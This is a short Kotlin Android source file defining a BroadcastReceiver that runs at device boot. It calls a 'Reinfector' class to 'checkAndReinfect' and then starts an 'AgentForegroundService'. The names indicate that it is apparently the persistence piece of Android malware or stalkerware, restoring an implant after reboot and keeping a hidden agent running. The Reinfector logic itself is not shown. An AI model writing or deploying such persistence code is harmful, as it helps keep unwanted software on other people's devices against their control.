package com.myapp.agent

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import androidx.core.content.ContextCompat

class BootAndScheduleReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        when (intent.action) {
            Intent.ACTION_BOOT_COMPLETED,
            Intent.ACTION_LOCKED_BOOT_COMPLETED -> {
                val state = Reinfector(context).checkAndReinfect()
                if (state == Reinfector.State.Installed ||
                    state == Reinfector.State.Reinstalled) {
                    ContextCompat.startForegroundService(
                        context,
                        Intent(context, AgentForegroundService::class.java),
                    )
                }
            }
        }
    }
}
